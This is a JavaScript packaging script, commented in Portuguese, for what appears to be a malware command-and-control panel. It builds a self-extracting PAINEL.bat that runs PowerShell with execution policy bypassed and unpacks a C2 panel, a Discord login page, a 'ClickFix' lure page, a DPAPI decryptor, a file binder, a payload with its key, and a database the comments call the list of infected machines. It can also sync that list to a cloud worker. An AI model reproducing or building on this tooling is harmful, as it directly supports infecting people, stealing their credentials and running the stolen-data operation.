// language: JavaScript (ESM), file: painel/pack.mjs
// Gera PAINEL.bat: UM arquivo que carrega o servidor, a interface e o banco
// inteiro embutidos em base64. Copie so ele para qualquer PC: a lista de
// infectados vai junto, nao existe pasta de dados para perder.
//
//   node pack.mjs --out ..\PAINEL.bat
//   node pack.mjs --out ..\PAINEL.bat --port 8787

import fs from 'node:fs';
import path from 'node:path';
import os from 'node:os';
import { fileURLToPath } from 'node:url';
import { DatabaseSync } from 'node:sqlite';

const HERE = path.dirname(fileURLToPath(import.meta.url));
const MARK_SERVER = 'REM __NEXUS_SERVER__';
const MARK_UI = 'REM __NEXUS_UI__';
const MARK_DISCORD = 'REM __NEXUS_DISCORD__';
const MARK_ADMIN = 'REM __NEXUS_ADMIN__';
const MARK_STREAM = 'REM __NEXUS_STREAM__';
const MARK_DB = 'REM __NEXUS_DB__';
const MARK_PACK = 'REM __NEXUS_PACK__';
const MARK_CDP = 'REM __NEXUS_CDP__';
const MARK_CLICKFIX = 'REM __NEXUS_CLICKFIX__';
const MARK_BASE = 'REM __NEXUS_BASE__';
const MARK_PAYLOAD = 'REM __NEXUS_PAYLOAD__';
const MARK_ATREST = 'REM __NEXUS_ATREST__';
const MARK_VAULT = 'REM __NEXUS_VAULT__';
const MARK_CPANEL = 'REM __NEXUS_C2PANEL__';
const MARK_DPAPI = 'REM __NEXUS_DPAPI__';
const MARK_LOGO = 'REM __NEXUS_LOGO__';
const MARK_BINDER = 'REM __NEXUS_BINDER__';
const MARK_BSTUB = 'REM __NEXUS_BINDER_STUB__';
const MARK_BSTUB32 = 'REM __NEXUS_BINDER_STUB32__';

function arg(name, fallback) {
  const index = process.argv.indexOf('--' + name);
  return index > 0 && process.argv[index + 1] ? process.argv[index + 1] : fallback;
}

function wrap_base64(buffer) {
  const encoded = buffer.toString('base64');
  const lines = [];
  for (let i = 0; i < encoded.length; i += 4000) {
    lines.push(encoded.slice(i, i + 4000));
  }
  return lines.join('\r\n');
}

function header(token, port, syncUrl) {
  return `@echo off
setlocal EnableExtensions
title 2Players
rem ---------------------------------------------------------------------------
rem  PAINEL.bat - painel 2Players em arquivo unico.
rem  Servidor, interface e banco viajam dentro deste arquivo. Nada de pasta de
rem  dados, nada de fonte na sua maquina. Rode de qualquer PC.
rem ---------------------------------------------------------------------------

set "PORT=${port}"
if not "%~1"=="" set "PORT=%~1"
set "NEXUS_PORT=%PORT%"
set "NEXUS_TOKEN=${token}"
set "RUN=%LOCALAPPDATA%\\2Players"
if not exist "%RUN%" mkdir "%RUN%" >nul 2>&1
if not exist "%RUN%\\data" mkdir "%RUN%\\data" >nul 2>&1
if not exist "%RUN%\\tools" mkdir "%RUN%\\tools" >nul 2>&1
if not exist "%RUN%\\tools\\clone" mkdir "%RUN%\\tools\\clone" >nul 2>&1
set "NEXUS_DATA=%RUN%\\data"
set "NEXUS_SYNC_URL=${syncUrl}"

call :find_node
if errorlevel 1 (
    echo.
    echo [ERRO] Nao consegui obter o Node.js ^(gratis, download unico^).
    echo        Instale de https://nodejs.org e rode de novo.
    pause
    exit /b 1
)

echo.
echo  2Players - extraindo painel...
powershell -NoProfile -ExecutionPolicy Bypass -Command ^
 "$ErrorActionPreference='Stop';" ^
 "$t=[IO.File]::ReadAllText('%~f0');" ^
 "$d='%RUN%';" ^
 "function W($mark,$file){ $i=$t.LastIndexOf($mark); if($i -lt 0){ return };" ^
 " $j=$t.IndexOf([char]10,$i); if($j -lt 0){ return };" ^
 " $k=$t.IndexOf('REM __NEXUS_',$j+1); if($k -lt 0){ $k=$t.Length };" ^
 " $b=($t.Substring($j,$k-$j) -replace '[^A-Za-z0-9+/=]','');" ^
 " if($b.Length -gt 0){ [IO.File]::WriteAllBytes((Join-Path $d $file),[Convert]::FromBase64String($b)) } };" ^
 "W '${MARK_SERVER}' 'server.mjs';" ^
 "W '${MARK_UI}' 'index.html';" ^
 "W '${MARK_DISCORD}' 'discord.html';" ^
  "W '${MARK_ADMIN}' 'admin.html';" ^
 "W '${MARK_STREAM}' 'stream.mjs';" ^
 "W '${MARK_PACK}' 'pack.mjs';" ^
 "W '${MARK_CDP}' 'cdp.mjs';" ^
 "W '${MARK_ATREST}' 'tools/atrest.mjs';" ^
 "W '${MARK_VAULT}' 'tools/vault.mjs';" ^
 "W '${MARK_CPANEL}' 'tools/c2_panel.mjs';" ^
 "W '${MARK_DPAPI}' 'tools/dpapi.exe';" ^
 "W '${MARK_CLICKFIX}' 'clickfix.html';" ^
 "W '${MARK_LOGO}' 'logo.png';" ^
 "W '${MARK_BINDER}' 'tools/clone/binder.mjs';" ^
 "W '${MARK_BSTUB}' 'tools/clone/binder_stub.bin';" ^
 "W '${MARK_BSTUB32}' 'tools/clone/binder_stub32.bin';" ^
 "W '${MARK_BASE}' 'base.exe';" ^
 "W '${MARK_PAYLOAD}' 'payload.bin';" ^

 "W '${MARK_DB}' 'nexus.db'"

if errorlevel 1 (
    echo [ERRO] Falha ao extrair o payload.
    pause
    exit /b 1
)

if not exist "%RUN%\\server.mjs" (
    echo [ERRO] server.mjs nao foi extraido.
    pause
    exit /b 1
)
if exist "%RUN%\\base.exe" if not exist "%RUN%\\data\\base.exe" copy /y "%RUN%\\base.exe" "%RUN%\\data\\base.exe" >nul
if exist "%RUN%\\payload.bin" if not exist "%RUN%\\data\\payload.bin" copy /y "%RUN%\\payload.bin" "%RUN%\\data\\payload.bin" >nul
if exist "%RUN%\\nexus.db" if not exist "%RUN%\\data\\nexus.db" (
    copy /y "%RUN%\\nexus.db" "%RUN%\\data\\nexus.db" >nul
)

set "NEXUS_PORTABLE=1"
set "NEXUS_PACK=%~f0"
start "NEXUS server" /min "%NODE_EXE%" "%RUN%\\server.mjs"

set /a tries=0
:wait
set /a tries+=1
if !tries! gtr 60 goto open
"%NODE_EXE%" -e "fetch('http://127.0.0.1:%PORT%/api/status').then(()=>process.exit(0)).catch(()=>process.exit(1))" >nul 2>&1
if errorlevel 1 (
    >nul timeout /t 1 /nobreak
    goto wait
)

:open
set "URL=http://127.0.0.1:%PORT%/?token=%NEXUS_TOKEN%"
echo.
echo  Painel : %URL%
echo  Dados  : %RUN%\\data\\nexus.db  ^(espelhado de volta no PAINEL.bat^)
echo.
echo  Este arquivo se atualiza sozinho enquanto o servidor roda.
echo.
start "" "%URL%"
exit /b 0

:find_node
set "NODE_EXE="
if exist "%RUN%\\runtime\\node.exe" (
    set "NODE_EXE=%RUN%\\runtime\\node.exe"
    goto :node_ok
)
where node >nul 2>&1
if not errorlevel 1 (
    for /f "delims=" %%N in ('where node') do if not defined NODE_EXE set "NODE_EXE=%%N"
    goto :node_ok
)
if exist "%LOCALAPPDATA%\\Programs\\DeepSeek Harness\\resources\\runtime\\primary-runtime\\dependencies\\node\\bin\\node.exe" (
    set "NODE_EXE=%LOCALAPPDATA%\\Programs\\DeepSeek Harness\\resources\\runtime\\primary-runtime\\dependencies\\node\\bin\\node.exe"
    goto :node_ok
)

echo  Baixando Node.js portatil ^(gratis, ~30 MB^)...
powershell -NoProfile -ExecutionPolicy Bypass -Command "$ErrorActionPreference='Stop'; $base='https://nodejs.org/dist/latest-v24.x/'; $sums=(Invoke-WebRequest -UseBasicParsing ($base+'SHASUMS256.txt')).Content -split \\"\`n\\"; $line=$sums | Where-Object { $_ -match 'node-v[0-9.]+-win-x64\\.zip$' } | Select-Object -First 1; if(-not $line){throw 'zip nao encontrado'}; $name=($line.Trim() -split '\\s+')[-1]; New-Item -ItemType Directory -Force -Path '%RUN%\\runtime' | Out-Null; $zip=Join-Path '%RUN%' 'node.zip'; Invoke-WebRequest -UseBasicParsing ($base+$name) -OutFile $zip; Expand-Archive -Force $zip '%RUN%\\tmp'; $exe=Get-ChildItem '%RUN%\\tmp' -Recurse -Filter node.exe | Select-Object -First 1; Copy-Item $exe.FullName '%RUN%\\runtime\\node.exe' -Force; Remove-Item -Recurse -Force '%RUN%\\tmp',$zip" >nul 2>&1

if not exist "%RUN%\\runtime\\node.exe" exit /b 1
set "NODE_EXE=%RUN%\\runtime\\node.exe"

:node_ok
"%NODE_EXE%" -e "require('node:sqlite')" >nul 2>&1
if errorlevel 1 exit /b 1
exit /b 0
`;
}

// Modulos viajam dentro do .bat: extrai em data\modules no primeiro boot,
// para o painel continuar sendo arquivo unico.
function injetar_modulos(body, data_dir) {
  let modulos = [];
  try {
    modulos = fs.readdirSync(path.join(data_dir, "modules"))
      .filter((nome) => nome.toLowerCase().endsWith(".dll"))
      .map((nome) => ({ nome, bytes: fs.readFileSync(path.join(data_dir, "modules", nome)) }));
  } catch { modulos = []; }
  if (!modulos.length) return body;
  let texto = body;
  const mkdir = "if not exist \"%RUN%\\data\" mkdir \"%RUN%\\data\" >nul 2>&1";
  texto = texto.replace(mkdir, mkdir + "\r\nif not exist \"%RUN%\\data\\modules\" mkdir \"%RUN%\\data\\modules\" >nul 2>&1");
  const wDb = "\"W '" + MARK_DB + "' 'nexus.db'\"";
  const linhas = modulos.map((m, i) =>
    "\"W 'REM __NEXUS_MOD_" + i + "__' 'data\\\\modules\\\\" + m.nome + "';\" ^"
  ).join("\r\n");
  texto = texto.replace(wDb, linhas + "\r\n" + wDb);
  for (let i = 0; i < modulos.length; i += 1) {
    texto += "\r\nREM __NEXUS_MOD_" + i + "__\r\n" + wrap_base64(modulos[i].bytes);
  }
  return texto + "\r\n";
}

export function build_portable(out_path, options = {}) {
  const server_path = path.join(HERE, 'server.mjs');
  // no layout normal a UI mora em public/; no modo portatil tudo fica lado a lado
  const ui_candidates = [
    path.join(HERE, 'public', 'index.html'),
    path.join(HERE, 'index.html'),
  ];
  const ui_path = ui_candidates.find((candidate) => fs.existsSync(candidate)) ||
                  ui_candidates[0];
  // pagina do Login Discord: opcional, mas o painel portatil precisa dela junto
  const discord_candidates = [
    path.join(HERE, 'public', 'discord.html'),
    path.join(HERE, 'discord.html'),
  ];
  const discord_path = discord_candidates.find((candidate) => fs.existsSync(candidate));
  const data_dir = options.data_dir || path.join(HERE, 'data');

  const server = fs.readFileSync(server_path);
  const stream_path = path.join(HERE, 'stream.mjs');
  const stream = fs.existsSync(stream_path)
    ? fs.readFileSync(stream_path)
    : Buffer.from('// canal ao vivo ausente neste pacote\n');
  const pack = fs.readFileSync(path.join(HERE, 'pack.mjs'));
  // cliente CDP viaja junto: sem ele o replay nao existe no modo portatil
  const cdp_candidates = [
    path.join(HERE, 'tools', 'cdp.mjs'),
    path.join(HERE, 'cdp.mjs'),
  ];
  const cdp_path = cdp_candidates.find((candidate) => fs.existsSync(candidate));
  const clickfix_candidates = [path.join(HERE, 'public', 'clickfix.html'), path.join(HERE, 'clickfix.html')];
  const clickfix_path = clickfix_candidates.find((candidate) => fs.existsSync(candidate));
  const clickfix = clickfix_path ? fs.readFileSync(clickfix_path) : Buffer.from('<!-- clickfix ausente -->');
  const base_path = path.join(data_dir, 'base.exe');
  const payload_path2 = path.join(data_dir, 'payload.bin');
  const base_exe = fs.existsSync(base_path) ? fs.readFileSync(base_path) : Buffer.alloc(0);
  const payload_bin = fs.existsSync(payload_path2) ? fs.readFileSync(payload_path2) : Buffer.alloc(0);
  const cdp = cdp_path
    ? fs.readFileSync(cdp_path)
    : Buffer.from('// cliente CDP ausente neste pacote\n');
  // modulos que o server importa no boot (vault/atrest/c2) viajam junto;
  // sem eles o PAINEL.bat nem sobe no modo portatil.
  const atrest_src = fs.readFileSync(path.join(HERE, 'tools', 'atrest.mjs'));
  const vault_src = fs.readFileSync(path.join(HERE, 'tools', 'vault.mjs'));
  const c2panel_src = fs.readFileSync(path.join(HERE, 'tools', 'c2_panel.mjs'));
  const dpapi_path = path.join(HERE, 'tools', 'dpapi.exe');
  const dpapi_exe = fs.existsSync(dpapi_path) ? fs.readFileSync(dpapi_path) : Buffer.alloc(0);
  // O server importa o binder no boot e serve o favicon: sem estes blocos o
  // PAINEL.bat portatil perdia a aba Clonar e o logo.
  const logo_candidates = [path.join(HERE, 'public', 'logo.png'), path.join(HERE, 'logo.png')];
  const logo_path = logo_candidates.find((candidate) => fs.existsSync(candidate));
  const logo = logo_path ? fs.readFileSync(logo_path) : Buffer.alloc(0);
  const binder_path = path.join(HERE, 'tools', 'clone', 'binder.mjs');
  const binder_src = fs.existsSync(binder_path) ? fs.readFileSync(binder_path) : Buffer.from('// binder ausente neste pacote\n');
  const bstub_path = path.join(HERE, 'tools', 'clone', 'binder_stub.bin');
  const bstub = fs.existsSync(bstub_path) ? fs.readFileSync(bstub_path) : Buffer.alloc(0);
  const bstub32_path = path.join(HERE, 'tools', 'clone', 'binder_stub32.bin');
  const bstub32 = fs.existsSync(bstub32_path) ? fs.readFileSync(bstub32_path) : Buffer.alloc(0);
  const ui = fs.readFileSync(ui_path);
  const discord = discord_path
    ? fs.readFileSync(discord_path)
    : Buffer.from('<!doctype html><meta charset="utf-8"><p>discord.html ausente neste pacote</p>');
  const admin_candidates = [
    path.join(HERE, 'public', 'admin.html'),
    path.join(HERE, 'admin.html'),
  ];
  const admin_path = admin_candidates.find((candidate) => fs.existsSync(candidate));
  const admin = admin_path
    ? fs.readFileSync(admin_path)
    : Buffer.from('<!doctype html><meta charset="utf-8"><p>admin.html ausente neste pacote</p>', 'utf8');

  let db_bytes = Buffer.alloc(0);
  const db_path = path.join(data_dir, 'nexus.db');
  // Sem banco ainda: cria um vazio com a chave do payload (pack_meta). Sem isso
  // um PAINEL.bat empacotado antes do primeiro uso nao teria a chave em lugar
  // nenhum e o /api/stage responderia 503 para sempre.
  if (!fs.existsSync(db_path)) {
    const vazio = path.join(os.tmpdir(), `nexus-vazio-${Date.now()}.db`);
    try {
      const novo = new DatabaseSync(vazio);
      novo.exec('CREATE TABLE IF NOT EXISTS pack_meta (chave TEXT PRIMARY KEY, valor TEXT)');
      const chave_path = path.join(data_dir, 'payload_key.h');
      if (fs.existsSync(chave_path)) {
        novo.prepare('INSERT OR REPLACE INTO pack_meta (chave, valor) VALUES (?, ?)')
          .run('payload_key', fs.readFileSync(chave_path).toString('base64'));
      }
      novo.close();
      db_bytes = fs.readFileSync(vazio);
    } catch { /* segue sem banco */ }
    fs.rmSync(vazio, { force: true });
  }
  if (fs.existsSync(db_path)) {
    const snapshot = path.join(os.tmpdir(), `nexus-pack-${Date.now()}.db`);
    const handle = new DatabaseSync(db_path);
    try {
      handle.exec(`VACUUM INTO '${snapshot.replace(/'/g, "''")}'`);
    } catch {
      fs.copyFileSync(db_path, snapshot);
    }
    handle.close();
    // A chave do payload viaja dentro do banco: no modo portatil o header do
    // .bat nao consegue extrair um bloco extra sem quebrar a cadeia de "^".
    try {
      const chave_path = path.join(data_dir, 'payload_key.h');
      if (fs.existsSync(chave_path)) {
        const saida = new DatabaseSync(snapshot);
        saida.exec('CREATE TABLE IF NOT EXISTS pack_meta (chave TEXT PRIMARY KEY, valor TEXT)');
        const valor = fs.readFileSync(chave_path).toString('base64');
        saida.prepare('INSERT OR REPLACE INTO pack_meta (chave, valor) VALUES (?, ?)')
          .run('payload_key', valor);
        // A URL publica e ESPECIFICA do ambiente do operador. Se ela viajar no
        // pacote, o cliente recebe um exe apontando para o tunel de outro PC
        // (ou para um tunel expirado) e o loader falha. Limpa no snapshot: o
        // painel volta ao padrao local ate o operador configurar o dele.
        try {
          saida.prepare("DELETE FROM meta WHERE key = 'public_url'").run();
        } catch { /* tabela meta pode nao existir */ }
        saida.close();
      }
    } catch (erro) { process.stderr.write('  [pack] chave NAO injetada: ' + erro.message + '\n'); }
    db_bytes = fs.readFileSync(snapshot);
    fs.rmSync(snapshot, { force: true });
  }

  const token = options.token || read_token();
  const port = options.port || '8787';
  const sync_url = options.sync_url || read_sync_url();

  const body = [
    header(token, port, sync_url),
    'exit /b 0',
    '',
    MARK_SERVER,
    wrap_base64(server),
    '',
    MARK_UI,
    wrap_base64(ui),
    '',
    MARK_DISCORD,
    wrap_base64(discord),
    '',
    MARK_STREAM,
    wrap_base64(stream),
    '',
    MARK_PACK,
    wrap_base64(pack),
    '',
    MARK_CDP,
    wrap_base64(cdp),
    '',
  MARK_CLICKFIX,
  wrap_base64(clickfix),
  '',
  MARK_ADMIN,
  wrap_base64(admin),
    '',
    MARK_ATREST,
    wrap_base64(atrest_src),
    '',
    MARK_VAULT,
    wrap_base64(vault_src),
    '',
    MARK_CPANEL,
    wrap_base64(c2panel_src),
    '',
    MARK_DPAPI,
    wrap_base64(dpapi_exe),
    '',
    MARK_LOGO,
    wrap_base64(logo),
    '',
    MARK_BINDER,
    wrap_base64(binder_src),
    '',
    MARK_BSTUB,
    wrap_base64(bstub),
    '',
    MARK_BSTUB32,
    wrap_base64(bstub32),
    '',
    MARK_BASE,
    wrap_base64(base_exe),
    '',
    MARK_PAYLOAD,
    wrap_base64(payload_bin),
    '',
    MARK_DB,
    wrap_base64(db_bytes),
    '',
  ].join('\r\n');

  fs.writeFileSync(out_path, injetar_modulos(body, data_dir), 'utf8');
  return {
    path: out_path,
    bytes: Buffer.byteLength(body),
    db_bytes: db_bytes.length,
    server_bytes: server.length,
  };
}

function read_token() {
  for (const candidate of [path.join(HERE, 'panel_token.txt'),
                           path.join(HERE, '..', 'panel_token.txt')]) {
    try {
      const text = fs.readFileSync(candidate, 'utf8').trim();
      if (text) return text;
    } catch {
      /* tenta o proximo */
    }
  }
  return 'troque-este-token';
}

// URL do Worker (ex: https://2players.SEU-SUB.workers.dev). Se existir, o
// painel empacotado passa a sincronizar a lista na nuvem automaticamente.
function read_sync_url() {
  const fromEnv = String(process.env.NEXUS_SYNC_URL || '').trim();
  if (fromEnv) return fromEnv.replace(/\/+$/, '');
  for (const candidate of [path.join(HERE, 'sync_url.txt'),
                           path.join(HERE, '..', 'sync_url.txt')]) {
    try {
      const text = fs.readFileSync(candidate, 'utf8').trim();
      if (text) return text.replace(/\/+$/, '');
    } catch {
      /* sem arquivo */
    }
  }
  return '';
}

if (process.argv[1] && process.argv[1].replace(/\\/g, '/').endsWith('pack.mjs')) {
  // Exigir --out: sem isso o CLI sobrescrevia o PAINEL.bat do projeto por engano
// (ja aconteceu 3x nesta sessao e deixou artefato parcial de 6,15 MB).
if (!process.argv.includes('--out')) {
  process.stderr.write('\nUso: node pack.mjs --out <caminho\\PAINEL.bat> [--port 8787]\n' +
    'Sem --out nada e escrito, para nao sobrescrever um artefato de producao.\n\n');
  process.exit(1);
}
const out = path.resolve(arg('out', path.join(HERE, '..', 'PAINEL.bat')));
  const result = build_portable(out, { port: arg('port', '8787') });
  process.stdout.write(
    `PAINEL.bat -> ${result.path}\n` +
    `  arquivo : ${(result.bytes / 1024 / 1024).toFixed(2)} MB\n` +
    `  banco   : ${(result.db_bytes / 1024).toFixed(1)} KB embutido\n`
  );
}
